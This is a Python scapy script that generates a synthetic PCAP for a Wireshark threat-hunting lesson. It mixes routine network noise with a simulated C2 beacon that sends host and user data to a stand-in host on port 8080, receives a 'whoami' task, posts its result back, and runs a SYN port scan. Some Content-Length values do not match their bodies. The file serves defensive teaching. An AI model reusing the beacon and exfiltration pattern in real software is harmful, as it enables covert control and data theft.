#!/usr/bin/env python3
"""
Lesson 4 Synthetic Enterprise Lab PCAP Generator
Emmanuel Corels Academy — Threat Hunting & Network Forensics with Wireshark
Generates lesson04_filters_lab.pcap with:
  - SSH admin noise (TCP/22)
  - ARP & ICMP chatter
  - Normal internal DNS + HTTP GET browsing (port 80)
  - Suspicious DNS lookup for update-cdn-telemetry.example -> 198.51.100.77
  - Suspicious C2 HTTP POST on non-standard port 8080 to 198.51.100.77
  - Rapid TCP SYN port scan burst from 10.10.1.40 against 10.10.20.50
All IPs, domains, and payloads are synthetic lab data.
"""
import os
from scapy.all import (
    Ether, ARP, IP, ICMP, TCP, UDP, DNS, DNSQR, DNSRR, Raw, wrpcap
)

OUT = os.environ.get("PCAP_OUT", "lesson04_filters_lab.pcap")

MAC_GW     = "00:11:22:33:44:01"
MAC_ADMIN  = "00:11:22:33:44:05"
MAC_DNS    = "00:11:22:33:44:10"
MAC_WK25   = "00:11:22:33:44:25"
MAC_WK40   = "00:11:22:33:44:40"
MAC_WK55   = "00:11:22:33:44:55"
MAC_SRV    = "00:11:22:33:44:50"
MAC_WEB    = "00:11:22:33:44:60"

IP_GW      = "10.10.1.1"
IP_ADMIN   = "10.10.1.5"
IP_DNS     = "10.10.1.10"
IP_WK25    = "10.10.1.25"
IP_WK40    = "10.10.1.40"
IP_WK55    = "10.10.1.55"
IP_SRV     = "10.10.20.50"
IP_WEB     = "10.10.50.10"
IP_C2      = "198.51.100.77"

# Fixed deterministic base timestamp: 2026-12-20 09:00:00 UTC
t = 1797757200.0
pkts = []

def add(pkt, dt=0.12):
    global t
    t += dt
    pkt.time = t
    pkts.append(pkt)

def add_arp(src_mac, src_ip, dst_ip, dst_mac):
    add(Ether(src=src_mac, dst="ff:ff:ff:ff:ff:ff") / ARP(op=1, hwsrc=src_mac, psrc=src_ip, pdst=dst_ip), 0.15)
    add(Ether(src=dst_mac, dst=src_mac) / ARP(op=2, hwsrc=dst_mac, psrc=dst_ip, hwdst=src_mac, pdst=src_ip), 0.02)

def add_icmp(src_mac, src_ip, dst_mac, dst_ip, seq):
    add(Ether(src=src_mac, dst=dst_mac) / IP(src=src_ip, dst=dst_ip) / ICMP(type=8, id=0x1337, seq=seq) / Raw(b"ecacademy-ping-check"), 0.25)
    add(Ether(src=dst_mac, dst=src_mac) / IP(src=dst_ip, dst=src_ip) / ICMP(type=0, id=0x1337, seq=seq) / Raw(b"ecacademy-ping-check"), 0.01)

def add_ssh_burst(sport, base_seq, base_ack, count=10):
    seq_c, seq_s = base_seq, base_ack
    for i in range(count):
        payload_c = f"SSH-2.0-enc-cmd-{i:02d}-padding-xxxxxxxxxxxx".encode()
        add(Ether(src=MAC_ADMIN, dst=MAC_SRV) / IP(src=IP_ADMIN, dst=IP_SRV) / TCP(sport=sport, dport=22, flags="PA", seq=seq_c, ack=seq_s) / Raw(payload_c), 0.08)
        seq_c += len(payload_c)
        payload_s = f"SSH-2.0-enc-rsp-{i:02d}-padding-yyyyyyyyyyyy".encode()
        add(Ether(src=MAC_SRV, dst=MAC_ADMIN) / IP(src=IP_SRV, dst=IP_ADMIN) / TCP(sport=22, dport=sport, flags="PA", seq=seq_s, ack=seq_c) / Raw(payload_s), 0.04)
        seq_s += len(payload_s)
    return seq_c, seq_s

def add_dns(src_mac, src_ip, qname, answer_ip, txid, sport):
    add(
        Ether(src=src_mac, dst=MAC_DNS)
        / IP(src=src_ip, dst=IP_DNS)
        / UDP(sport=sport, dport=53)
        / DNS(id=txid, rd=1, qd=DNSQR(qname=qname, qtype="A")),
        0.20,
    )
    add(
        Ether(src=MAC_DNS, dst=src_mac)
        / IP(src=IP_DNS, dst=src_ip)
        / UDP(sport=53, dport=sport)
        / DNS(id=txid, qr=1, aa=0, rd=1, ra=1, qd=DNSQR(qname=qname, qtype="A"), an=DNSRR(rrname=qname, ttl=300, rdata=answer_ip)),
        0.02,
    )

def add_http_exchange(src_mac, src_ip, dst_mac, dst_ip, sport, dport, req_bytes, rsp_bytes, seq_c=1000, seq_s=5000):
    # 3-way handshake
    add(Ether(src=src_mac, dst=dst_mac) / IP(src=src_ip, dst=dst_ip) / TCP(sport=sport, dport=dport, flags="S", seq=seq_c), 0.15)
    add(Ether(src=dst_mac, dst=src_mac) / IP(src=dst_ip, dst=src_ip) / TCP(sport=dport, dport=sport, flags="SA", seq=seq_s, ack=seq_c + 1), 0.02)
    add(Ether(src=src_mac, dst=dst_mac) / IP(src=src_ip, dst=dst_ip) / TCP(sport=sport, dport=dport, flags="A", seq=seq_c + 1, ack=seq_s + 1), 0.01)
    # Request
    add(Ether(src=src_mac, dst=dst_mac) / IP(src=src_ip, dst=dst_ip) / TCP(sport=sport, dport=dport, flags="PA", seq=seq_c + 1, ack=seq_s + 1) / Raw(req_bytes), 0.05)
    # Response
    add(Ether(src=dst_mac, dst=src_mac) / IP(src=dst_ip, dst=src_ip) / TCP(sport=dport, dport=sport, flags="PA", seq=seq_s + 1, ack=seq_c + 1 + len(req_bytes)) / Raw(rsp_bytes), 0.06)
    # Teardown
    add(Ether(src=src_mac, dst=dst_mac) / IP(src=src_ip, dst=dst_ip) / TCP(sport=sport, dport=dport, flags="FA", seq=seq_c + 1 + len(req_bytes), ack=seq_s + 1 + len(rsp_bytes)), 0.03)
    add(Ether(src=dst_mac, dst=src_mac) / IP(src=dst_ip, dst=src_ip) / TCP(sport=dport, dport=sport, flags="FA", seq=seq_s + 1 + len(rsp_bytes), ack=seq_c + 2 + len(req_bytes)), 0.02)

# 1. Background ARP + ICMP + SSH admin noise (Batch 1)
add_arp(MAC_GW, IP_GW, IP_WK25, MAC_WK25)
add_arp(MAC_GW, IP_GW, IP_WK40, MAC_WK40)
add_icmp(MAC_WK25, IP_WK25, MAC_GW, IP_GW, 1)
add_icmp(MAC_WK55, IP_WK55, MAC_GW, IP_GW, 2)
seq_c, seq_s = add_ssh_burst(51422, 10000, 20000, count=12)

# 2. Normal DNS + HTTP GET browsing by workstation 10.10.1.25
add_dns(MAC_WK25, IP_WK25, "docs.ecacademy.local", IP_WEB, 0x4101, 53101)
req1 = (
    b"GET /guides/getting-started.html HTTP/1.1\r\n"
    b"Host: docs.ecacademy.local\r\n"
    b"User-Agent: Mozilla/5.0 (X11; Linux x86_64)\r\n"
    b"Accept: text/html\r\n\r\n"
)
rsp1 = (
    b"HTTP/1.1 200 OK\r\n"
    b"Content-Type: text/html\r\n"
    b"Content-Length: 38\r\n\r\n"
    b"<html><body>Welcome to Docs</body></html>"
)
add_http_exchange(MAC_WK25, IP_WK25, MAC_WEB, IP_WEB, 49210, 80, req1, rsp1, 1100, 5100)

# More background noise (Batch 2)
add_arp(MAC_WK55, IP_WK55, IP_GW, MAC_GW)
add_icmp(MAC_WK25, IP_WK25, MAC_GW, IP_GW, 3)
seq_c, seq_s = add_ssh_burst(51422, seq_c, seq_s, count=10)

# 3. Suspicious DNS lookup from compromised workstation 10.10.1.40
add_dns(MAC_WK40, IP_WK40, "update-cdn-telemetry.example", IP_C2, 0x99a1, 54820)

# 4. Suspicious C2 HTTP POST on non-standard port 8080 to 198.51.100.77
c2_body = b"host=wkstn-040&user=jdoe&status=alive&ver=2.4"
c2_req = (
    b"POST /api/v1/checkin HTTP/1.1\r\n"
    b"Host: update-cdn-telemetry.example:8080\r\n"
    b"User-Agent: TelemetrySync/2.4\r\n"
    b"Content-Type: application/x-www-form-urlencoded\r\n"
    + f"Content-Length: {len(c2_body)}\r\n\r\n".encode()
    + c2_body
)
c2_rsp_body = b'{"task":"whoami","sleep":30}'
c2_rsp = (
    b"HTTP/1.1 200 OK\r\n"
    b"Content-Type: application/json\r\n"
    + f"Content-Length: {len(c2_rsp_body)}\r\n\r\n".encode()
    + c2_rsp_body
)
add_http_exchange(MAC_WK40, IP_WK40, MAC_GW, IP_C2, 52881, 8080, c2_req, c2_rsp, 3000, 7000)

# More background noise (Batch 3)
add_arp(MAC_GW, IP_GW, IP_WK55, MAC_WK55)
add_icmp(MAC_WK55, IP_WK55, MAC_GW, IP_GW, 4)
seq_c, seq_s = add_ssh_burst(51422, seq_c, seq_s, count=8)

# 5. Another normal HTTP GET from 10.10.1.25
add_dns(MAC_WK25, IP_WK25, "intranet.ecacademy.local", IP_WEB, 0x4102, 53102)
req2 = (
    b"GET /status/health HTTP/1.1\r\n"
    b"Host: intranet.ecacademy.local\r\n"
    b"User-Agent: Mozilla/5.0 (X11; Linux x86_64)\r\n\r\n"
)
rsp2 = b"HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: 2\r\n\r\nOK"
add_http_exchange(MAC_WK25, IP_WK25, MAC_WEB, IP_WEB, 49215, 80, req2, rsp2, 2100, 6100)

# 6. Rapid TCP SYN port scan burst from 10.10.1.40 -> 10.10.20.50
scan_ports = [21, 23, 80, 135, 139, 443, 445, 3389, 5985, 8080]
for idx, p in enumerate(scan_ports):
    sport = 60100 + idx
    add(Ether(src=MAC_WK40, dst=MAC_SRV) / IP(src=IP_WK40, dst=IP_SRV) / TCP(sport=sport, dport=p, flags="S", seq=9000 + idx * 10), 0.015)
    add(Ether(src=MAC_SRV, dst=MAC_WK40) / IP(src=IP_SRV, dst=IP_WK40) / TCP(sport=p, dport=sport, flags="RA", seq=0, ack=9000 + idx * 10 + 1), 0.005)

# 7. Second C2 check-in on port 8080
c2_body2 = b"host=wkstn-040&task_out=ecacademy\\jdoe"
c2_req2 = (
    b"POST /api/v1/result HTTP/1.1\r\n"
    b"Host: update-cdn-telemetry.example:8080\r\n"
    b"User-Agent: TelemetrySync/2.4\r\n"
    b"Content-Type: application/x-www-form-urlencoded\r\n"
    + f"Content-Length: {len(c2_body2)}\r\n\r\n".encode()
    + c2_body2
)
c2_rsp2 = b'HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 13\r\n\r\n{"ack":"ok"}'
add_http_exchange(MAC_WK40, IP_WK40, MAC_GW, IP_C2, 52890, 8080, c2_req2, c2_rsp2, 4000, 8000)

# Final background noise (Batch 4)
add_arp(MAC_ADMIN, IP_ADMIN, IP_SRV, MAC_SRV)
add_icmp(MAC_WK25, IP_WK25, MAC_GW, IP_GW, 5)
add_ssh_burst(51422, seq_c, seq_s, count=6)

wrpcap(OUT, pkts)
print(f"Wrote {len(pkts)} packets to {OUT}")
